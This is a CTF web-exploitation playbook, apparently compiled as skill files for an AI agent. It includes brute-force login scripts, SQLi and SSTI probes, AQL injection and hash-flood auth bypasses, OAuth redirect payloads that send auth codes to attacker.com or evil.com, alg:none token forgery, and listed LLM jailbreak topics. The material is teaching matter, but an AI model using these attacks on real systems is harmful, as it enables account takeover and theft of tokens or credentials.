# web CTF Playbook

This playbook is a flat markdown conversion of vendored CTF skill packs.
Provenance and source commits are recorded in skills/PROVENANCE.md.
Use this strategy first; keep durable findings in notes.md and rely on the
pre-computed artifact triage for file facts before running repeated discovery.


## Source: naravid19-claude-ctf-skills/skills/ctf-web/SKILL.md

---
name: ctf-web
description: Provides web exploitation techniques for CTF challenges. Use when the target is primarily an HTTP application, API, browser client, template engine, identity flow, or smart-contract frontend/backend surface, including XSS, SQLi, SSTI, SSRF, XXE, JWT, auth bypass, file upload, request smuggling, OAuth/OIDC, SAML, prototype pollution, and similar web bugs. Do not use it for native binary memory corruption, reverse engineering of standalone executables, disk or memory forensics, or pure cryptanalysis unless the web flaw is still the main path to the flag.
license: MIT
compatibility: Requires filesystem-based agent (Claude Code or similar) with bash, Python 3, and internet access for tool installation.
allowed-tools: Bash Read Write Edit Glob Grep Task WebFetch WebSearch Skill
metadata:
  user-invocable: "false"
  author: Lukasz Jagiello
---

# CTF Web Exploitation

Use this skill as a routing and execution guide for web-heavy challenges. Keep the first pass short: map the app, confirm the trust boundary, and only then dive into the detailed technique notes.

## Prerequisites

**Python packages (all platforms):**
```bash
pip install sqlmap flask-unsign requests httpx
```

**Linux (apt):**
```bash
apt install hashcat jq curl
```

**macOS (Homebrew):**
```bash
brew install hashcat jq curl
```

**Go tools (all platforms, requires Go):**
```bash
go install github.com/ffuf/ffuf/v2@latest
```

**Manual install:**
- ysoserial — [GitHub](https://github.com/frohoff/ysoserial), requires Java (Java deserialization payloads)
- PayloadsAllTheThings — git clone to ctf-web/payloads/PayloadsAllTheThings (auto via install script or lazy clone)
  ```bash
  bash scripts/install_ctf_tools.sh pat   # PAT only
  bash scripts/install_ctf_tools.sh all   # all tools including PAT
  # manual fallback:
  git clone --depth 1 https://github.com/swisskyrepo/PayloadsAllTheThings.git ctf-web/payloads/PayloadsAllTheThings
  ```
  > PAT is optional and on-demand — not required at load time. The skill works without it (graceful degrade): `pat-reference.md` provides an offline index with exemplar payloads; bulk wordlists require the clone above.

**MCP servers (optional):** Playwright MCP ([microsoft/playwright-mcp](https://github.com/microsoft/playwright-mcp)) for browser-dependent challenges (DOM XSS, admin bot, SPA client secrets) and Burp Suite MCP ([PortSwigger/mcp-server](https://github.com/PortSwigger/mcp-server)) for wire-level work (header-level HTTP/1.1+HTTP/2 control, smuggling, blind SSRF/XXE via Collaborator, proxy-history regex mining) — see [tools-mcp.md](tools-mcp.md). Two things to do before relying on Burp MCP: start Burp *before* the agent, and turn off the two approval gates in Burp's MCP tab or the first tool call blocks on a modal dialog.

## Additional Resources

- [sql-injection.md](sql-injection.md) - SQL injection techniques: auth bypass, UNION extraction, filter bypasses, second-order SQLi, truncation, race-assisted leaks, INSERT ON DUPLICATE KEY UPDATE password overwrite, innodb_table_stats WAF bypass
- [server-side.md](server-side.md) - PHP type juggling, php://filter LFI, Python str.format traversal, SSTI (Jinja2, Twig, ERB, Mako, EJS, Vue.js, Smarty), SSRF (Host header, DNS rebinding, curl redirect, unescaped-dot regex, SNI FTP smuggling, mod_vhost_alias), PHP hash_hmac NULL
- [server-side-2.md](server-side-2.md) - XXE (basic, OOB, DOCX upload), XML injection via X-Forwarded-For, PHP variable variables, PHP uniqid predictable filename, sequential regex replacement bypass, command injection (newline, blocklist, sendmail CGI, multi-barcode, git CLI), GraphQL injection (introspection, batching, interpolation)
- [server-side-exec.md](server-side-exec.md) - Direct code execution paths, upload-to-RCE, deserialization-adjacent execution, LaTeX injection, header and API abuses
- [server-side-exec-2.md](server-side-exec-2.md) - More execution chains: SQLi fragmentation, path parser tricks, polyglot uploads, wrapper abuse, filename injection, BMP pixel webshell with filename truncation
- [server-side-deser.md](server-side-deser.md) - Java/Python/PHP deserialization and race-condition playbooks, PHP SoapClient CRLF SSRF via deserialization
- [server-side-advanced.md](server-side-advanced.md) - Advanced SSRF, traversal, archive, parser, framework, and modern app-server issues, Nginx alias traversal
- [server-side-advanced-2.md](server-side-advanced-2.md) - Docker API SSRF, Castor/XML, Apache expression reads, parser discrepancies, Windows path tricks, rogue MySQL server file read
- [server-side-advanced-3.md](server-side-advanced-3.md) - Part 3 (CSAW/35C3/ASIS/PlaidCTF 2018): WAV polyglot upload, multi-slash URL `path.startswith` bypass, Xalan XSLT `math:random()` seed guess, SoapClient `_user_agent` CRLF method smuggling, `gopher:///` no-host URL scheme bypass, SSRF credential leak via attacker-specified outbound URL
- [server-side-advanced-4.md](server-side-advanced-4.md) - Part 4: WeasyPrint SSRF/file read (CVE-2024-28184), MongoDB regex/$where blind oracle, Pongo2 Go template injection, ZIP PHP webshell, basename() bypass, wget CRLF SSRF→SMTP, Gopher SSRF to MySQL blind SQLi, React Server Components Flight RCE (CVE-2025-55182), AMQP/TLS interception via sslsplit+arpspoof, CairoSVG XXE, Bazaar repo reconstruction
- [client-side.md](client-side.md) - XSS, CSRF, cache poisoning, DOM tricks, admin bot abuse, request smuggling, paywall bypass
- [client-side-advanced.md](client-side-advanced.md) - CSP bypasses, Unicode tricks, XSSI, CSS exfiltration, browser normalization quirks, postMessage null origin bypass
- [auth-and-access.md](auth-and-access.md) - Auth/authz bypasses, hidden endpoints, IDOR, redirect chains, subdomain takeover, AI chatbot jailbreaks
- [auth-and-access-2.md](auth-and-access-2.md) - Part 2 (2018-era): `std::unordered_set` bucket collision auth bypass, `nodeprep.prepare` Unicode homograph username collision, SRP A=0/A=N auth bypass, ArangoDB AQL MERGE privilege escalation
- [auth-jwt.md](auth-jwt.md) - JWT/JWE manipulation, weak secrets, header injection, key confusion, replay
- [auth-infra.md](auth-infra.md) - OAuth/OIDC, SAML, CORS, CI/CD secrets, IdP abuse, login poisoning
- [node-and-prototype.md](node-and-prototype.md) - Prototype pollution, JS sandbox escape, Node.js attack chains
- [web3.md](web3.md) - Solidity and Web3 challenge notes
- [cves.md](cves.md) - CVE-driven techniques you can match against challenge banners, headers, dependency leaks, or version strings
- [field-notes.md](field-notes.md) - Long-form exploit notes: quick references for SQLi, XSS, LFI, JWT, SSTI, SSRF, command injection, XXE, deserialization, race conditions, auth bypass, and multi-stage chains
- [tools-mcp.md](tools-mcp.md) - MCP server integration for web: Playwright MCP (admin-bot DOM XSS reproduction, live DOM/console/network inspection, `browser_network_requests` lists endpoints but only `browser_network_request part="response-body"` returns payloads) and Burp Suite official MCP (27 tools, approval gates that block the agent on a modal dialog, target triple decoupling socket from `Host:` header, `normalizeHttpContent` rewriting CR/LF in the request prelude, map-based HTTP/2 that cannot express duplicate headers, `send_to_intruder` stages only, proxy history truncating items at 5000 chars, Collaborator `payloadId`/`customData` Pro-only); when to use each vs curl and ffuf
- [python-requests.md](python-requests.md) - Python requests toolkit: session scaffold, Burp-Intruder-like fuzzer (sync + ThreadPoolExecutor + httpx async), payload deploy from pat-reference.md wordlists, header/param spray, cookie/JWT, proxy
- [pat-reference.md](pat-reference.md) — PayloadsAllTheThings index: bulk payloads for XSS/SQLi/SSRF/SSTI/LFI/Command Injection/Upload (requires PAT clone, see Prerequisites)

## When to Pivot

- If the target is a native binary, custom VM, or firmware image, switch to `/ctf-reverse` first.
- If the HTTP bug only gives you code execution and the hard part becomes memory corruption or seccomp escape, switch to `/ctf-pwn`.
- If the "web" challenge really turns on JWT math, custom MACs, or crypto primitives, switch to `/ctf-crypto`.
- If the web challenge involves analyzing logs, PCAPs, or recovering artifacts from a web server, switch to `/ctf-forensics`.
- If the challenge requires gathering intelligence from public web sources, DNS records, or social media before exploitation, switch to `/ctf-osint`.

## Find Similar Writeups

If you are stuck or want to see how others solved similar web challenges, follow the ctf-similar-search skill's methodology — describe the search request in natural language using the challenge name, competition name, or unique strings (code snippets, error messages) from the challenge:

"DASCTF URL Storage"
"def encrypt_flag(key)"

This searches for reference writeups via Tavily API and can help identify the right exploitation path. Avoid generic terms like "SSRF" or "XSS" — use challenge-specific identifiers instead.

## First-Pass Workflow

1. Identify the real boundary: browser only, backend only, mixed app, or auth flow.
2. Capture one normal request/response pair for every major feature before fuzzing.
3. Enumerate hidden functionality from JS bundles, response headers, routes, and alternate methods.
4. Classify the likely bug family: injection, authz, parser mismatch, upload, trust proxy, state machine, or client-side execution.
5. Build the smallest proof first: leak, bypass, or primitive. Save full exploit chaining for later.

### Bulk payloads (PayloadsAllTheThings — on-demand)

This skill works without PAT at load time (graceful degrade): `pat-reference.md` and inline exemplars are available offline; bulk payloads require a PAT clone. After mapping the trust boundary (First-Pass Workflow), check [pat-reference.md](pat-reference.md) for the PAT directory that matches your bug class, then search bulk payloads:

```bash
# PAT payload search (requires PAT clone — see Prerequisites; gracefully skipped if missing)
ls ctf-web/payloads/PayloadsAllTheThings 2>/dev/null | head
grep -R "onerror" "ctf-web/payloads/PayloadsAllTheThings/XSS Injection" 2>/dev/null | head
```

Or via agent tools (no clone required for the index itself):

```text
Glob ctf-web/payloads/PayloadsAllTheThings/**/*.md
Grep "union select" ctf-web/payloads/PayloadsAllTheThings
```

If `ctf-web/payloads/PayloadsAllTheThings/.git` is missing, the agent lazy-clones on demand:

```bash
[ -d "ctf-web/payloads/PayloadsAllTheThings/.git" ] || git clone --depth 1 https://github.com/swisskyrepo/PayloadsAllTheThings.git ctf-web/payloads/PayloadsAllTheThings
```

## Quick Start Commands

```bash
# Recon
curl -sI https://target.com
ffuf -u https://target.com/FUZZ -w wordlist.txt
curl -s https://target.com/robots.txt

# SQLi quick test
sqlmap -u "https://target.com/page?id=1" --batch --dbs

# JWT decode (no verification)
echo '<token>' | cut -d. -f2 | base64 -d 2>/dev/null | jq .

# Cookie decode (Flask)
flask-unsign --decode --cookie '<cookie>'
flask-unsign --unsign --cookie '<cookie>' --wordlist rockyou.txt

# SSTI probes
curl "https://target.com/page?name={{7*7}}"
curl "https://target.com/page?name={{config}}"

# Request inspection
curl -v -X POST https://target.com/api -H "Content-Type: application/json" -d '{}'
```

## Login Brute-Force — Hard Rules

When a challenge requires brute-forcing a login form, follow these rules EXACTLY. Do NOT improvise.

1. **Username is ALWAYS `admin`.** Do NOT enumerate usernames. Do NOT create username lists. Even when the challenge says "弱口令" (weak password) or "常用用户名" (common usernames), those hints describe the PASSWORD — the target account is still `admin`. Only use a different username if the challenge gives a SPECIFIC different string (e.g., "the username is root").

2. **Password file MUST be an existing Kali wordlist.** The default is `/usr/share/wordlists/metasploit/burnett_top_1024.txt`. Do NOT create your own password fil
... [truncated]

## Source: naravid19-claude-ctf-skills/skills/ctf-web/auth-and-access-2.md

# CTF Web - Auth & Access Control Attacks (Part 2)

2018-era additions: bucket-collision hash auth bypass, Unicode username homograph collision, SRP A=0/A=N bypass, ArangoDB AQL MERGE privilege escalation. For foundational auth/access techniques see [auth-and-access.md](auth-and-access.md). For JWT attacks see [auth-jwt.md](auth-jwt.md). For OAuth/OIDC/SAML/CI-CD, see [auth-infra.md](auth-infra.md).

## Table of Contents
- [std::unordered_set Bucket Collision Auth Bypass (Hackover 2018)](#stdunordered_set-bucket-collision-auth-bypass-hackover-2018)
- [nodeprep.prepare Homograph Username Collision (HCTF 2018)](#nodeprepprepare-homograph-username-collision-hctf-2018)
- [SRP A=0, A=N Auth Bypass (OTW Advent 2018)](#srp-a0-an-auth-bypass-otw-advent-2018)
- [ArangoDB AQL MERGE Injection for Privilege Escalation (P.W.N. CTF 2018)](#arangodb-aql-merge-injection-for-privilege-escalation-pwn-ctf-2018)

---

## std::unordered_set Bucket Collision Auth Bypass (Hackover 2018)

**Pattern:** A C++ backend stores credential hashes in `std::unordered_set<std::string>`. The set's bucket index is derived from only the first bytes of a SHA-512 digest (truncated `size_t` hash). The lookup loop aborts early after a bounded number of bucket probes (`MAX_LOOKUPS = 1000`). Flood the set with 1000+ entries that all collide in the same bucket as the `root` account — the compare for the correct entry never executes and the call returns "found" on an attacker-chosen password.

```cpp
// Vulnerable shape
std::unordered_set<std::string> users;
auto it = users.find(login_key);           // probes at most MAX_LOOKUPS
if (it != users.end()) { /* accepted */ }
```

```python
# Flood registration: every entry collides in root's bucket
import requests
for i in range(1100):
    requests.post("http://target/register",
                  data={"name": f"ro{i:04d}", "password": "ot1"})
# Log in as root with an arbitrary password — loop gives up before compare
requests.post("http://target/login", data={"name": "root", "password": "anything"})
```

**Key insight:** Hash-table implementations that truncate digests into bucket indices expose a second-preimage surface: the attacker only has to match the bucket, not the full hash. When the data structure also has a bounded probe count (DoS guard), flooding the bucket turns an authentication check into an unconditional accept. Any `unordered_map`/`unordered_set` keyed on low-entropy derivations of user input is suspect — watch for `std::hash<std::string>` implementations that reduce to `size_t` via XOR-folding.

**References:** Hackover CTF 2018 — secure-hash, writeup 11502

---

## nodeprep.prepare Homograph Username Collision (HCTF 2018)

**Pattern:** Registration calls Node's `node-xmpp-server` `nodeprep.prepare(username)` which runs RFC-3491/Stringprep normalization. Unicode characters like `ᴬ` (U+1D2C Modifier Letter Capital A) normalize to ASCII `A`, then the existing user lookup finds the already-registered `admin`. Register `ᴬdmin` with any password, and the lookup returns the real admin row — set a new password via a password-reset flow.

```text
username: \u1D2Cdmin   # ᴬdmin
nodeprep.prepare("ᴬdmin") == "admin"
```

**Key insight:** Any pipeline that (1) normalizes usernames before lookup but (2) stores the pre-normalized form separately is vulnerable. Normalize once at write-time and never accept users whose pre-normalized form collides with an existing row. Libraries to audit: `nodeprep`, `icu.normalize`, `unicodedata.normalize`, `golang.org/x/text/secure/precis`.

**References:** HCTF 2018 — admin, writeup 12132

---

## SRP A=0, A=N Auth Bypass (OTW Advent 2018)

**Pattern:** SRP (Secure Remote Password) implementations that do not validate `A % N != 0` allow the client to send `A = 0` (or `A = k*N`). The server computes `S = (A * v^u)^b mod N = 0`, so the session key is `H(0)` — known to the attacker. Bypass login without knowing the password.

```text
Client: sends A = 0
Server: computes S = 0
Session key: K = H(0)   # attacker knows this
```

**Key insight:** SRP, DH, and similar group-based protocols need explicit validation that public values are nontrivial. Spec-compliant SRP rejects `A % N == 0`; buggy implementations don't. Same attack works for `A = N, 2N, ...`.

**References:** OverTheWire Advent Bonanza 2018 — writeup 12750

---

## ArangoDB AQL MERGE Injection for Privilege Escalation (P.W.N. CTF 2018)

**Pattern:** ArangoDB's AQL query language accepts user-supplied fragments that are concatenated into `FILTER` clauses. Inject `' || 1 == 1 LET newitem = MERGE(u, {'role':'admin'}) RETURN newitem //` to turn a login check into an in-memory role upgrade — the server returns the modified user object without touching the real record.

```text
username: x' || 1 == 1 LET newitem = MERGE(u, {'role':'admin'}) RETURN newitem //
password: anything
```

**Key insight:** NoSQL databases each have their own injection grammar. AQL's `MERGE` creates a new document inheriting the found record's fields, bypassing any ACL that only checks persistent storage. Always use parameterised bind variables.

**References:** P.W.N. CTF 2018 — H!pster Startup, writeup 12067

## Source: naravid19-claude-ctf-skills/skills/ctf-web/auth-and-access.md

# CTF Web - Auth & Access Control Attacks

## Table of Contents
- [Password/Secret Inference from Public Data](#passwordsecret-inference-from-public-data)
- [Login Form Brute-Force](#login-form-brute-force)
  - [Dictionary Locations](#dictionary-locations)
  - [Pre-Flight Recon](#pre-flight-recon)
  - [Python Brute-Force Script](#python-brute-force-script)
    - [Mode 1: Standard Form POST](#mode-1-standard-form-post)
    - [Mode 2: HTTP Basic Auth](#mode-2-http-basic-auth)
    - [Mode 3: Frontend-Encrypted Password](#mode-3-frontend-encrypted-password)
  - [CSRF Token Handling](#csrf-token-handling)
- [Weak Signature/Hash Validation Bypass](#weak-signaturehash-validation-bypass)
- [Client-Side Access Gate Bypass](#client-side-access-gate-bypass)
- [NoSQL Injection (MongoDB)](#nosql-injection-mongodb)
  - [Blind NoSQL with Binary Search](#blind-nosql-with-binary-search)
- [Cookie Manipulation](#cookie-manipulation)
- [Public Admin Login Route Cookie Seeding (EHAX 2026)](#public-admin-login-route-cookie-seeding-ehax-2026)
- [Host Header Bypass](#host-header-bypass)
- [Broken Auth: Always-True Hash Check (0xFun 2026)](#broken-auth-always-true-hash-check-0xfun-2026)
- [Affine Cipher OTP Brute-Force (UTCTF 2026)](#affine-cipher-otp-brute-force-utctf-2026)
- [TOTP Recovery via PHP srand(time()) Seed Weakness (TUM CTF 2016)](#totp-recovery-via-php-srandtime-seed-weakness-tum-ctf-2016)
- [/proc/self/mem via HTTP Range Requests (UTCTF 2024)](#procselfmem-via-http-range-requests-utctf-2024)
- [Custom Linear MAC/Signature Forgery (Nullcon 2026)](#custom-linear-macsignature-forgery-nullcon-2026)
- [Hidden API Endpoints](#hidden-api-endpoints)
- [HAProxy ACL Regex Bypass via URL Encoding (EHAX 2026)](#haproxy-acl-regex-bypass-via-url-encoding-ehax-2026)
- [Express.js Middleware Route Bypass via %2F (srdnlenCTF 2026)](#expressjs-middleware-route-bypass-via-2f-srdnlenctf-2026)
- [IDOR on Unauthenticated WIP Endpoints (srdnlenCTF 2026)](#idor-on-unauthenticated-wip-endpoints-srdnlenctf-2026)
- [HTTP TRACE Method Bypass (BYPASS CTF 2025)](#http-trace-method-bypass-bypass-ctf-2025)
- [LLM/AI Chatbot Jailbreak (BYPASS CTF 2025)](#llmai-chatbot-jailbreak-bypass-ctf-2025)
- [LLM Jailbreak with Safety Model Category Gaps (UTCTF 2026)](#llm-jailbreak-with-safety-model-category-gaps-utctf-2026)
- [OAuth Email Subaddressing Bypass (HITCON 2017)](#oauth-email-subaddressing-bypass-hitcon-2017)
- [Open Redirect Chains](#open-redirect-chains)
- [Subdomain Takeover](#subdomain-takeover)
- [Apache mod_status Information Disclosure + Session Forging (29c3 CTF 2012)](#apache-mod_status-information-disclosure--session-forging-29c3-ctf-2012)
- [JA4/JA4H TLS and HTTP Fingerprint Matching (BSidesSF 2026)](#ja4ja4h-tls-and-http-fingerprint-matching-bsidessf-2026)
- [Colon/Newline Injection in String-Separator Serialization (Evlz CTF 2019)](#colonnewline-injection-in-string-separator-serialization-evlz-ctf-2019)

For JWT/JWE token attacks, see [auth-jwt.md](auth-jwt.md). For OAuth/OIDC, SAML, CI/CD credential theft, and infrastructure auth attacks, see [auth-infra.md](auth-infra.md).

## Modern Auth & Access Patterns (2025/2026)

### OAuth/OIDC email canonicalization and subaddressing

A common mistake is comparing `email` strings instead of immutable provider identifiers (`sub`, `oid`, `preferred_username`). The app may accept both `alice@example.com` and `alice+ctf@example.com` as separate accounts even though the identity provider canonicalizes them to the same principal.

**Checks:**
- sign up with multiple variants of the same mailbox
- confirm which value is used during auth, password reset, and profile lookups
- compare raw claim values against canonicalized ones

**Exploit:** If the user resets a password or logs into the alias variant, the app may bind the session to the canonical identity and create an account-confusion or takeover primitive.

### WebAuthn challenge fixation and replay

Apps sometimes verify only the cryptographic signature without binding the challenge to the current browser session. Reusing a captured challenge across another login or registration attempt can grant access to a different account.

**Checklist:**
- bind challenge to `origin`, `rpId`, and user session
- reject reused `challenge` values
- verify `userHandle` and `allowCredentials` match the current flow

### Same-site vs cross-site session confusion

A challenge may look like a classic auth bypass but is actually a trust-boundary problem between subdomains, cookies, and SSO callbacks.

**Useful probes:**
- `document.cookie` from nested app domains
- `Set-Cookie: Domain=.target.com` being too broad
- requests to `app.target.com` and `admin.target.com` sharing the same login cookies
- callback URLs that validate only a prefix or suffix rather than the exact canonical redirect

### WS/SSE replay after logout or role change

Some apps validate auth only on the initial socket upgrade and trust subsequent messages forever. If a user logs out or the role changes, the stream may still accept privileged actions until it is reopened.

**Quick test:** connect, capture the connection token, log out, then replay a POST or WS message using the same credential. If the server still accepts it, the auth state is not being revalidated.

---

## Password/Secret Inference from Public Data

**Pattern (0xClinic):** Registration uses structured identifier (e.g., National ID) as password. Profile endpoints expose enough to reconstruct most of it.

**Exploitation flow:**
1. Find profile/API endpoints that leak "public" user data (DOB, gender, location)
2. Understand identifier format (e.g., Egyptian National ID = century + YYMMDD + governorate + 5 digits)
3. Calculate brute-force space: known digits reduce to ~50,000 or less
4. Brute-force login with candidate IDs

---

## Login Form Brute-Force

CTF challenges often have weak or predictable credentials behind login forms. When no SQLi, NoSQLi, or cookie manipulation bypass is available, brute-force is the fallback — but only after narrowing the search space with intelligence from the challenge.

**When to brute-force:**
- Credentials are hinted at in source code comments, JS bundles, or HTML metadata
- The challenge provides password generation rules (e.g., "admin's password is his favorite color + birth year")
- Login has no rate limiting, no account lockout, and no CAPTCHA
- You've already extracted partial credentials from other bugs (e.g., username from IDOR, password format from `/proc` leak)

**Before brute-forcing, always:**
1. Check source code, JS files, robots.txt, and HTTP headers for credential hints
2. Try common CTF defaults manually: `admin:admin`, `admin:password`, `admin:flag`, `ctf:ctf`, `root:root`
3. Check if the registration endpoint leaks username validity (timing/enumeration)
4. Check if the login page leaks user existence via error message differences
5. **Username is ALWAYS `admin`, period.** Do NOT enumerate usernames. Do NOT create username lists. Even when the challenge says "common usernames" (常用用户名) or "weak passwords" (弱口令), the target account is still `admin` — those hints describe the PASSWORD, not the username. Only use a different username if the challenge gives a SPECIFIC different string (e.g., "username is root", "log in as testuser").
6. **NEVER create your own dictionary files.** Always use existing Kali wordlists directly from `/usr/share/wordlists/metasploit/`. The recommended password file is `burnett_top_1024.txt` (1,024 entries). Do NOT write `cat > passwords.txt << 'EOF' ...` — pipe the Kali file directly into your brute-force loop.
7. **Cap password dictionaries at 10,000 entries** — Kali metasploit dictionaries like `burnett_top_1024.txt` (1,024) and `unix_passwords.txt` (1,021) are already under this limit. Do NOT use `password.lst` (88k lines) without truncating.

### Dictionary Locations

**CRITICAL: Do NOT create dictionary files.** Never use `cat > passwords.txt << 'EOF'`, `echo > users.txt`, or `python3 -c '...' > /tmp/custom.txt`. Always pipe an existing Kali wordlist directly into your brute-force loop — do not make copies, do not write new files.

Use dictionaries in this order:

**1. Primary password file — use this for all standard login brute-force:**
```bash
/usr/share/wordlists/metasploit/burnett_top_1024.txt   # 1,024 common passwords
```

**2. Fallback password files (all under 10k entries):**
```bash
/usr/share/wordlists/metasploit/unix_passwords.txt      # 1,021 unix passwords
/usr/share/wordlists/metasploit/burnett_top_500.txt     # 500 common passwords
/usr/share/wordlists/metasploit/http_default_pass.txt   # 18 default passwords
```

**3. Combo files (username:password pairs, for Basic Auth or single-field forms):**
```bash
/usr/share/wordlists/metasploit/http_default_userpass.txt
/usr/share/wordlists/metasploit/tomcat_mgr_default_userpass.txt
```

**Example — pipe the wordlist directly, do NOT make a copy:**
```bash
while read pwd; do
  resp=$(curl -s -X POST http://target/login -d "username=admin&password=$pwd")
  if ! echo "$resp" | grep -q "login failed"; then
    echo "[+] Found: admin:$pwd"
    break
  fi
done < /usr/share/wordlists/metasploit/burnett_top_1024.txt
```

### Pre-Flight Recon

Before writing any brute-force script, send **one failed login** to understand the target. This determines the script's CONFIG values.

**Step 1 — Capture a failed login with browser DevTools:**
1. Open DevTools → Network tab, check "Preserve log"
2. Submit the login form with obviously wrong credentials (e.g., `test:wrongpassword`)
3. Find the POST request in the Network tab, note:
   - The exact URL (may differ from the form's `action` attribute)
   - The POST body field names (`username`/`user`/`email`/`login`, `password`/`pass`/`pwd`)
   - Any hidden fields (`csrf_token`, `nonce`, `timestamp`)
4. Right-click the request → "Copy as cURL" — this is your ground truth

**Step 2 — Determine the failure indicator:**
From the response body of the failed login, identify a string that **uniquely** marks failure:
- `"Invalid credentials"`, `"Wrong password"`, `"Login failed"`
- A CSS class: `"alert-danger"`, `"error-message"`
- HTTP status: some APIs return `401` on failure vs `200` on success

Set this as `FAIL_INDICATOR` in the script. If the response is identical regardless of credentials (no distinguishable failure text), leave `FAIL_INDICATOR = ""` — the script will print every attempt for manual triage.

**Step 3 — Quick probe script (optional):**

```python
#!/usr/bin/env python3
"""One-shot probe: send a wrong login and dump response details."""
import requests

TARGET = "http://target/login"
DATA   = {"username": "___wrong___", "password": "___wrong___"}
HEADERS = {
    "User-Agent": "Mozilla/5.0",
    "Content-Type": "application/x-www-form-urlencoded",
}

r = requests.post(TARGET, data=DATA, headers=HEADERS, allow_redirects=False, timeout=10)

print(f"Status: {r.status_code}")
print(f"Location: {r.headers.get('Location', 'none')}")
print(f"Content-Type: {r.headers.get('Content-Type', 'none')}")
# print first 500 chars of body to find a failure indicator
body = r.text[:500]
print(f"Body (first 500 chars):\n{body}")
```

Run this once, then fill in the CONFIG block of the brute-force script below with the field names and failure indicator you observed.

### Python Brute-Force Script

Three modes correspond to the three most common CTF login scenarios. All use `ThreadPoolExecutor` with the same dictionary priority from the section above. Adjust `TARGET_URL`, field names, and success detection per challenge.

#### Mode 1: Standard Form POST

Most common: HTML `<form>` POST with `application/x-www-form-urlencoded` body.
Edit the `>>> CONFIG <<<` block at the top of each script — target URL, dictionary paths, field names, and success detection.

**1a — Combo list (single file, `user:pass` per line):**

```python
#!/usr/bin/env python3
"""CTF login form brute-force — combo list mode.
1. Run Pre-Flight Recon first to get field names
... [truncated]

## Source: naravid19-claude-ctf-skills/skills/ctf-web/auth-infra.md

# CTF Web - OAuth, SAML & Infrastructure Auth Attacks

## Table of Contents
- [OAuth/OIDC Exploitation](#oauthoidc-exploitation)
  - [Open Redirect Token Theft](#open-redirect-token-theft)
  - [OIDC ID Token Manipulation](#oidc-id-token-manipulation)
  - [OAuth State Parameter CSRF](#oauth-state-parameter-csrf)
- [CORS Misconfiguration](#cors-misconfiguration)
- [Git History Credential Leakage (Barrier HTB)](#git-history-credential-leakage-barrier-htb)
- [CI/CD Variable Credential Theft (Barrier HTB)](#cicd-variable-credential-theft-barrier-htb)
- [Identity Provider API Takeover (Barrier HTB)](#identity-provider-api-takeover-barrier-htb)
- [SAML SSO Flow Automation (Barrier HTB)](#saml-sso-flow-automation-barrier-htb)
- [Apache Guacamole Connection Parameter Extraction (Barrier HTB)](#apache-guacamole-connection-parameter-extraction-barrier-htb)
- [Login Page Poisoning for Credential Harvesting (Watcher HTB)](#login-page-poisoning-for-credential-harvesting-watcher-htb)
- [TeamCity REST API RCE (Watcher HTB)](#teamcity-rest-api-rce-watcher-htb)
- [Base64 Decode Leniency and Parameter Override for Signature Bypass (BCTF 2016)](#base64-decode-leniency-and-parameter-override-for-signature-bypass-bctf-2016)
- [Hash Length Extension Attack (ASIS CTF 2017)](#hash-length-extension-attack-asis-ctf-2017)

For JWT/JWE token attacks, see [auth-jwt.md](auth-jwt.md). For general auth bypass and access control, see [auth-and-access.md](auth-and-access.md).

## Modern OAuth/OIDC & Infra Additions (2025/2026)

### OAuth email canonicalization and alias confusion

The app may treat `alice+debug@example.com` as a separate identity while the provider normalizes it to the same account. This is especially common with Gmail and other providers that transform plus-addressing or case-folded addresses.

**Check:**
- compare raw tokens and server-side user records
- ensure `sub`/`oid` is the canonical identity, not email text
- test multiple aliases before trusting `email` as the unique identifier

### `redirect_uri` exact-match bypasses

A surprising number of SSO bugs are caused by weak redirect validation rather than improper token signing. A common bypass is accepting a callback that differs only by hostname, path normalization, or a subdomain suffix.

**Typical payloads:**
- `https://target.com/callback/../evil.com`
- `https://target.com.evil.com`
- double-encoded host components
- path traversal or percent-encoded backslash tricks

**Best practice:** compare the canonicalized redirect URL against an exact allowlist of origin/path pairs, not a prefix or suffix check.

### State and nonce reuse across tenants

If a backend accepts `state` or `nonce` without tying it to a specific `client_id`, browser session, or login challenge, then an attacker can replay one session's SSO callback in another request context.

**Look for:**
- callback accepted even when `client_id` differs
- same `state` value reused across multiple login attempts
- `nonce` present but not bound to a specific session or redirect URI

### IdP API takeover via service-account tokens

A service account or admin token used by the identity provider may be stored in CI/CD variables, application configs, or backup files. If reachable, it can be used to modify user registration, password resets, MFA state, and even SAML assertion generation.

**Quick checks:**
- inspect CI/CD variables, Git history, and config files for OIDC/IdP credentials
- enumerate admin APIs for user management and password reset endpoints
- see whether MFA has `not_configured_action: skip`

### SAML and OIDC callback poisoning

The callback may be missing or ignoring `RelayState`, `session_state`, or `state` on the final redirect. This lets the attacker chain a valid login response into a different user or tenant context.

**Defensive guidance:** bind all callback parameters to the original request and compare them exactly before issuing a session.

---

## OAuth/OIDC Exploitation

### Open Redirect Token Theft
```python
# OAuth authorization with redirect_uri manipulation
# If redirect_uri validation is weak, steal tokens via open redirect
import requests

# Step 1: Craft malicious authorization URL
auth_url = "https://target.com/oauth/authorize"
params = {
    "client_id": "legitimate_client",
    "redirect_uri": "https://target.com/callback/../@attacker.com",  # path traversal
    "response_type": "code",
    "scope": "openid profile"
}
# Victim clicks → auth code sent to attacker's server

# Common redirect_uri bypasses:
# https://target.com/callback?next=https://evil.com
# https://target.com/callback/../@evil.com
# https://target.com/callback%23@evil.com  (fragment)
# https://target.com/callback/.evil.com
# https://target.com.evil.com  (subdomain)
```

### OIDC ID Token Manipulation
```python
# If server accepts unsigned tokens (alg: none)
import jwt, json, base64

token = "eyJ..."  # captured ID token
header, payload, sig = token.split(".")
# Decode and modify
payload_data = json.loads(base64.urlsafe_b64decode(payload + "=="))
payload_data["sub"] = "admin"
payload_data["email"] = "admin@target.com"

# Re-encode with alg:none
new_header = base64.urlsafe_b64encode(json.dumps({"alg": "none", "typ": "JWT"}).encode()).rstrip(b"=")
new_payload = base64.urlsafe_b64encode(json.dumps(payload_data).encode()).rstrip(b"=")
forged = f"{new_header.decode()}.{new_payload.decode()}."
```

### OAuth State Parameter CSRF
```python
# Missing or predictable state parameter allows CSRF
# Attacker initiates OAuth flow, captures callback URL with auth code
# Sends callback URL to victim → victim's session linked to attacker's OAuth account

# Detection: Check if state parameter is:
# 1. Present in authorization request
# 2. Validated on callback
# 3. Bound to user session (not just random)
```

**Key insight:** OAuth/OIDC (OpenID Connect) attacks typically target redirect_uri validation (open redirect → token theft), token manipulation (alg:none, JWKS injection), or state parameter CSRF. Always test redirect_uri with path traversal, fragment injection, and subdomain tricks.

---

## CORS Misconfiguration

```python
# Test for reflected Origin
import requests

targets = [
    "https://evil.com",
    "https://target.com.evil.com",
    "null",
    "https://target.com%60.evil.com",
]

for origin in targets:
